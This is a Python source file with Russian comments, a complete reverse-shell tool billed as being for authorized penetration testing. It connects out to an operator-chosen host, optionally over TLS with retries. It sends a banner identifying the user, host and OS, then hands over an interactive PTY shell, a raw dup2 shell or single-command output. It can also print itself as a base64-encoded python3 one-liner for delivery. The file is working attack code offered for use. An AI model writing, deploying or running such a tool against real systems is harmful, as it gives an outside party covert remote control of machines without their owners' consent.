#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
revshell.py - обратная оболочка для авторизованного пентеста.

Режимы:
  * интерактив (по умолчанию): TCP-коннект к оператору -> stdin/stdout/stderr
    в сокет -> псевдотерминал (PTY) -> шелл (/bin/sh -i).
  * одноразовый (--exec CMD): команда выполняется, весь вывод уходит оператору.
  * без PTY (--no-pty): прямой dup2 в сокет, без псевдотерминала.

Устойчивость: таймауты коннекта, ретраи с backoff, TLS (в т.ч. с клиентским
сертификатом), читаемые сообщения об ошибках вместо голых трейсбеков.

Только для авторизованных работ. Python 3.8+, только стандартная библиотека.
"""

import argparse
import base64
import errno
import os
import platform
import pty
import select
import signal
import socket
import ssl
import subprocess
import sys
import time

ERRNO_TEXT = {
    errno.ECONNREFUSED: "соединение отклонено (порт закрыт или слушателя нет)",
    errno.ETIMEDOUT: "превышен таймаут соединения",
    errno.EHOSTUNREACH: "хост недостижим",
    errno.ENETUNREACH: "сеть недостижима",
    errno.EADDRNOTAVAIL: "нет свободного локального адреса",
    errno.EACCES: "доступ запрещен",
    errno.EPIPE: "обрыв канала (peer закрыл соединение)",
    errno.ECONNRESET: "соединение сброшено удаленной стороной",
}

DEFAULT_SHELL = "/bin/sh"


def log(msg):
    sys.stderr.write("[revshell] " + msg + "\n")
    sys.stderr.flush()


def describe_os_error(exc):
    err = getattr(exc, "errno", None)
    if err in ERRNO_TEXT:
        tail = ERRNO_TEXT[err]
    else:
        tail = getattr(exc, "strerror", None) or str(exc)
    if err:
        return tail + " (errno=" + str(err) + " " + os.strerror(err) + ")"
    return tail


def collect_info():
    """Короткая карточка машины - уходит оператору баннером."""
    info = {}
    try:
        info["host"] = socket.gethostname()
    except Exception:
        info["host"] = "unknown"
    try:
        import pwd
        info["user"] = pwd.getpwuid(os.getuid()).pw_name
    except Exception:
        info["user"] = os.environ.get("USER") or os.environ.get("LOGNAME") or str(os.getuid())
    info["uid"] = os.getuid()
    try:
        info["cwd"] = os.getcwd()
    except Exception:
        info["cwd"] = "?"
    info["pid"] = os.getpid()
    try:
        info["kernel"] = platform.platform()
    except Exception:
        info["kernel"] = "unknown"
    return info


def build_ssl_context(args):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    if args.tls_verify:
        ctx.check_hostname = True
        ctx.verify_mode = ssl.CERT_REQUIRED
        if args.tls_ca:
            ctx.load_verify_locations(args.tls_ca)
        else:
            ctx.load_default_certs(ssl.Purpose.SERVER_AUTH)
    else:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    if args.tls_cert:
        ctx.load_cert_chain(args.tls_cert, args.tls_key)
    return ctx


def connect(host, port, timeout, retries, delay, tls_ctx):
    """Коннект с ретраями и backoff. Бросает ConnectionError с внятной причиной."""
    last = None
    for attempt in range(1, retries + 1):
        try:
            sock = socket.create_connection((host, port), timeout=timeout)
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            if tls_ctx is not None:
                sock = tls_ctx.wrap_socket(sock, server_hostname=host)
            return sock
        except socket.timeout as exc:
            last = exc
            log("таймаут соединения (попытка " + str(attempt) + "/" + str(retries) + ")")
        except ssl.SSLError as exc:
            last = exc
            log("TLS-ошибка: " + str(exc))
            break
        except OSError as exc:
            last = exc
            log("ошибка соединения: " + describe_os_error(exc)
                + " (попытка " + str(attempt) + "/" + str(retries) + ")")
        if attempt < retries:
            time.sleep(delay * attempt)
    if isinstance(last, OSError):
        reason = describe_os_error(last)
    elif last is not None:
        reason = str(last)
    else:
        reason = "неизвестная причина"
    raise ConnectionError("не удалось подключиться к " + host + ":" + str(port) + " - " + reason)


def send_banner(sock):
    info = collect_info()
    msg = ("[+] соединение принято: " + info["user"] + "@" + info["host"]
           + " pid=" + str(info["pid"]) + " uid=" + str(info["uid"])
           + " cwd=" + info["cwd"] + " os=" + info["kernel"] + "\n")
    try:
        sock.sendall(msg.encode("utf-8", "replace"))
    except OSError as exc:
        log("не удалось отправить баннер: " + describe_os_error(exc))


def run_exec(sock, command, shell):
    """Одноразовый режим: команда, весь stdout/stderr - оператору."""
    try:
        proc = subprocess.Popen(
            [shell, "-c", command],
            stdout=sock.fileno(),
            stderr=sock.fileno(),
            stdin=subprocess.DEVNULL,
            close_fds=True,
        )
    except OSError as exc:
        try:
            sock.sendall(("[!] exec failed: " + describe_os_error(exc) + "\n").encode())
        except OSError:
            pass
        return 127
    code = proc.wait()
    try:
        sock.sendall(("\n[+] exit=" + str(code) + "\n").encode())
    except OSError:
        pass
    return code


def run_raw(sock, shell):
    """Режим без PTY: прямой dup2 трех стандартных потоков на сокет."""
    try:
        os.dup2(sock.fileno(), 0)
        os.dup2(sock.fileno(), 1)
        os.dup2(sock.fileno(), 2)
        os.execve(shell, [shell, "-i"], os.environ.copy())
    except OSError as exc:
        try:
            sock.sendall(("[!] exec " + shell + " failed: " + describe_os_error(exc) + "\n").encode())
        except OSError:
            pass
        os._exit(127)


def run_interactive(sock, shell):
    """Интерактивный режим с псевдотерминалом: релей сокет <-> PTY."""
    try:
        pid, fd = pty.fork()
    except OSError as exc:
        log("не удалось создать PTY (" + describe_os_error(exc) + ") - перехожу на dup2")
        run_raw(sock, shell)
        return 0

    if pid == 0:
        # дочерний процесс: он и станет шеллом
        try:
            os.execve(shell, [shell, "-i"], os.environ.copy())
        except OSError as exc:
            try:
                os.write(2, ("exec " + shell + " failed: " + describe_os_error(exc) + "\n").encode())
            except Exception:
                pass
        os._exit(127)

    # родитель: гоняем байты между сокетом и мастером PTY
    try:
        while True:
            try:
                ready, _, _ = select.select([sock, fd], [], [], 1.0)
            except OSError as exc:
                if exc.errno == errno.EINTR:
                    continue
                raise
            if sock in ready:
                try:
                    data = sock.recv(4096)
                except OSError as exc:
                    log("обрыв при чтении из сокета: " + describe_os_error(exc))
                    break
                if not data:
                    log("оператор закрыл соединение")
                    break
                try:
                    os.write(fd, data)
                except OSError as exc:
                    log("ошибка записи в PTY: " + describe_os_error(exc))
                    break
            if fd in ready:
                try:
                    data = os.read(fd, 4096)
                except OSError:
                    # EIO на Linux = дочерний шелл умер
                    break
                if not data:
                    break
                try:
                    sock.sendall(data)
                except OSError as exc:
                    log("ошибка отправки в сокет: " + describe_os_error(exc))
                    break
    finally:
        try:
            os.close(fd)
        except OSError:
            pass
        try:
            os.waitpid(pid, 0)
        except OSError:
            pass
    return 0


def one_liner(args):
    """Собирает однострочник: base64 payload -> temp -> exec."""
    try:
        with open(os.path.abspath(__file__), "rb") as fh:
            raw = fh.read()
    except OSError as exc:
        log("не удалось прочитать собственный payload: " + describe_os_error(exc))
        return ""
    b64 = base64.b64encode(raw).decode("ascii")
    return ("python3 -c \"import base64,os,sys,tempfile;"
            "f=tempfile.NamedTemporaryFile(delete=False,suffix='.py');"
            "f.write(base64.b64decode('" + b64 + "'));f.close();"
            "os.execv(sys.executable,[sys.executable,f.name])\"")


def build_parser():
    p = argparse.ArgumentParser(
        prog="revshell.py",
        description="Обратная оболочка для авторизованного пентеста.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    p.add_argument("-H", "--host", required=True, help="адрес оператора")
    p.add_argument("-P", "--port", type=int, default=443, help="порт оператора (по умолчанию 443)")
    p.add_argument("-s", "--shell", default=DEFAULT_SHELL, help="путь к шеллу (по умолчанию /bin/sh)")
    p.add_argument("-e", "--exec", dest="exec_cmd", help="выполнить одну команду и вернуть вывод")
    p.add_argument("--no-pty", action="store_true", help="без псевдотерминала (прямой dup2)")
    p.add_argument("--timeout", type=float, default=8.0, help="таймаут коннекта, сек")
    p.add_argument("--retries", type=int, default=3, help="число попыток коннекта")
    p.add_argument("--retry-delay", type=float, default=2.0, help="базовая задержка между попытками, сек")
    p.add_argument("--tls", action="store_true", help="обернуть соединение в TLS")
    p.add_argument("--tls-verify", action="store_true", help="проверять сертификат оператора")
    p.add_argument("--tls-ca", help="CA-файл для проверки сертификата")
    p.add_argument("--tls-cert", help="клиентский сертификат")
    p.add_argument("--tls-key", help="ключ клиентского сертификата")
    p.add_argument("--print-one-liner", action="store_true",
                   help="напечатать однострочник с payload и выйти")
    return p


def main(argv=None):
    args = build_parser().parse_args(argv)

    if args.print_one_liner:
        print(one_liner(args))
        return 0

    try:
        signal.signal(signal.SIGPIPE, signal.SIG_IGN)
    except (AttributeError, ValueError):
        pass

    if not os.path.exists(args.shell):
        log("шелл " + args.shell + " не найден - проверь путь")
        return 2
    if not os.access(args.shell, os.X_OK):
        log("шелл " + args.shell + " не исполняемый")
        return 2

    tls_ctx = build_ssl_context(args) if args.tls else None
    try:
        sock = connect(args.host, args.port, args.timeout,
                       max(1, args.retries), args.retry_delay, tls_ctx)
    except ConnectionError as exc:
        log(str(exc))
        return 1
    except ssl.SSLError as exc:
        log("TLS-ошибка: " + str(exc))
        return 1

    log("соединение установлено: " + args.host + ":" + str(args.port))
    rc = 0
    try:
        sock.settimeout(None)
        send_banner(sock)
        if args.exec_cmd:
            rc = run_exec(sock, args.exec_cmd, args.shell)
        elif args.no_pty:
            run_raw(sock, args.shell)
            rc = 0
        else:
            rc = run_interactive(sock, args.shell)
    except KeyboardInterrupt:
        log("прервано")
        rc = 130
    except OSError as exc:
        log("сбой сессии: " + describe_os_error(exc))
        rc = 1
    finally:
        try:
            sock.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass
        try:
            sock.close()
        except OSError:
            pass
    return rc


if __name__ == "__main__":
    sys.exit(main())
